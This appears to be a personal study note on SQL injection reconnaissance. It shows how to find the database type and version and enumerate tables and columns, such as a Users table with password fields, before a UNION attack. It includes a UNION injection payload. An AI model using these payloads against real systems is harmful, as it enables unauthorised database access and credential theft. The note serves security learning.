- Do this BEFORE a UNION data-extraction attack if we don't know table/column names yet

---
## Find DB Type & Version
```sql
SELECT @@version                 -- Microsoft, MySQL
SELECT * FROM v$version          -- Oracle
SELECT version()                 -- PostgreSQL
```
- Try each one via UNION — whichever works tells us both the type AND version in one shot:
```sql
' UNION SELECT @@version--
```

---
## List Tables (most databases — NOT Oracle)
```sql
SELECT * FROM information_schema.tables
```
- Returns table names (e.g. `Products`, `Users`, `Feedback`)

---
## List Columns in a Specific Table
```sql
SELECT * FROM information_schema.columns WHERE table_name = 'Users'
```
- Returns column names + data types (e.g. `Username varchar`, `Password varchar`) — tells us exactly what to pull and whether it's string-compatible for [[SQL Injection — UNION Attacks]]

---
## Oracle (doesn't have information_schema, uses its own views)
```sql
SELECT * FROM all_tables                                    -- list tables
SELECT * FROM all_tab_columns WHERE table_name = 'USERS'     -- list columns
```